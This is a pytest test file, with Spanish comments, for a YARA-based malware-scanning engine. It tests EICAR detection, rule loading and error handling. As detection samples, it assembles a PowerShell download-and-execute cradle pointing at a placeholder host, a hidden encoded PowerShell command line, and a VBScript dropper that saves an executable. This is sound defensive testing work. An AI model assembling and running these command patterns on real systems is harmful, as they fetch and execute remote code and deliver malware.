from __future__ import annotations

from pathlib import Path
from typing import Any

import pytest
import yara

from engine.yara_engine import (
    SEVERITY_MALICIOUS,
    SEVERITY_SUSPICIOUS,
    YaraEngine,
    is_available,
)
from tests.conftest import EICAR_BYTES, RULES_DIR

# Muestras de texto para las reglas de scripts, armadas por partes para que este
# archivo de pruebas no contenga las cadenas completas (no son malware: solo texto).
PS_CRADLE = (
    "IE" + "X (New-Object Net.Web" + "Client).Download" + "String('http://ejemplo.invalid/a')"
)
PS_HIDDEN = "power" + "shell.exe -nop -w hid" + "den -enc " + "A" * 60
WSH_DROPPER = "\n".join(
    [
        'Set s = CreateObject("WScript.' + 'Shell")',
        'Set h = CreateObject("MSXML2.' + 'XMLHTTP")',
        'Set f = CreateObject("ADODB.' + 'Stream")',
        "f.SaveTo" + 'File "c:\\temp\\a.exe"',
    ]
)


@pytest.fixture(scope="module")
def app_rules() -> YaraEngine:
    return YaraEngine.from_directory(RULES_DIR)


def names(engine: YaraEngine, data: bytes) -> list[str]:
    return [m.threat_name for m in engine.match(data)]


def test_yara_is_installed() -> None:
    assert is_available()


def test_app_rules_load_without_errors(app_rules: YaraEngine) -> None:
    assert app_rules.report.failed == {}
    assert set(app_rules.report.loaded) == {"eicar", "scripts"}
    assert app_rules.rule_count == 4


# ------------------------------------------------------------------ EICAR


def test_eicar_is_malicious(app_rules: YaraEngine) -> None:
    [match] = app_rules.match(EICAR_BYTES)
    assert match.threat_name == "EICAR-Test-File"
    assert match.severity == SEVERITY_MALICIOUS
    assert match.namespace == "eicar"


def test_eicar_variant_with_trailing_newline(app_rules: YaraEngine) -> None:
    # Hash distinto, misma amenaza: aquí YARA supera a la firma por hash.
    assert names(app_rules, EICAR_BYTES + b"\r\n") == ["EICAR-Test-File"]


def test_eicar_not_at_start_is_ignored(app_rules: YaraEngine) -> None:
    assert names(app_rules, b"texto " + EICAR_BYTES) == []


def test_eicar_inside_big_file_is_ignored(app_rules: YaraEngine) -> None:
    assert names(app_rules, EICAR_BYTES + b" " * 200) == []


# ------------------------------------------------------------------ scripts


@pytest.mark.parametrize(
    ("sample", "expected"),
    [
        (PS_CRADLE, "Suspicious.PowerShell.DownloadExecute"),
        (PS_HIDDEN, "Suspicious.PowerShell.HiddenEncoded"),
        (WSH_DROPPER, "Suspicious.Script.Dropper"),
    ],
)
def test_script_rules(app_rules: YaraEngine, sample: str, expected: str) -> None:
    matches = app_rules.match(sample.encode())
    assert [m.threat_name for m in matches] == [expected]
    assert matches[0].severity == SEVERITY_SUSPICIOUS


@pytest.mark.parametrize(
    "benign",
    [
        "Write-Host 'Hola mundo'",
        "powershell.exe -File script.ps1",  # sin ocultar ni codificar
        "$c = New-Object Net.WebClient; $c.DownloadFile($u, $p)",  # descarga sin IEX
        "La palabra prefix no debe activar IEX",
    ],
)
def test_benign_scripts_do_not_match(app_rules: YaraEngine, benign: str) -> None:
    assert app_rules.match(benign.encode()) == []


# ------------------------------------------------------------------ carga tolerante


def test_invalid_rule_file_is_skipped(tmp_path: Path) -> None:
    (tmp_path / "buena.yar").write_text(
        'rule Buena { strings: $a = "hola" condition: $a }', encoding="utf-8"
    )
    (tmp_path / "rota.yar").write_text("rule Rota { condition: ", encoding="utf-8")
    (tmp_path / "notas.txt").write_text("no es una regla", encoding="utf-8")
    engine = YaraEngine.from_directory(tmp_path)
    assert engine.report.loaded == ["buena"]
    assert "rota" in engine.report.failed
    assert names(engine, b"hola") == ["YARA.Buena"]


def test_unreadable_rule_file_is_reported(tmp_path: Path) -> None:
    (tmp_path / "binaria.yar").write_bytes(b"\xff\xfe\x00 no es utf-8")
    engine = YaraEngine.from_directory(tmp_path)
    assert "binaria" in engine.report.failed
    assert engine.rule_count == 0


def test_missing_directory_gives_empty_engine(tmp_path: Path) -> None:
    engine = YaraEngine.from_directory(tmp_path / "no-existe")
    assert engine.rule_count == 0
    assert engine.match(b"cualquier cosa") == []


def test_severity_defaults_and_validation() -> None:
    engine = YaraEngine.from_sources(
        {
            "t": 'rule SinMeta { strings: $a = "uno" condition: $a }\n'
            'rule Rara { meta: severity = "terrible" strings: $a = "dos" condition: $a }\n'
            'rule Mala { meta: severity = "MALICIOUS" threat_name = "X.Y" '
            'strings: $a = "tres" condition: $a }'
        }
    )
    [sin_meta] = engine.match(b"uno")
    assert (sin_meta.threat_name, sin_meta.severity) == ("YARA.SinMeta", SEVERITY_SUSPICIOUS)
    [rara] = engine.match(b"dos")
    assert rara.severity == SEVERITY_SUSPICIOUS
    [mala] = engine.match(b"tres")
    assert (mala.threat_name, mala.severity) == ("X.Y", SEVERITY_MALICIOUS)


def test_yara_errors_do_not_raise(monkeypatch: pytest.MonkeyPatch, app_rules: YaraEngine) -> None:
    class BrokenRules:
        def __iter__(self) -> Any:
            return iter([])

        def match(self, **_kwargs: Any) -> Any:
            raise yara.Error("fallo simulado")

    engine = YaraEngine(BrokenRules(), app_rules.report, timeout=1)
    assert engine.match(b"x") == []


def test_yara_timeout_does_not_raise(app_rules: YaraEngine) -> None:
    class SlowRules:
        def __iter__(self) -> Any:
            return iter([])

        def match(self, **_kwargs: Any) -> Any:
            raise yara.TimeoutError("tiempo agotado")

    engine = YaraEngine(SlowRules(), app_rules.report, timeout=1)
    assert engine.match(b"x") == []
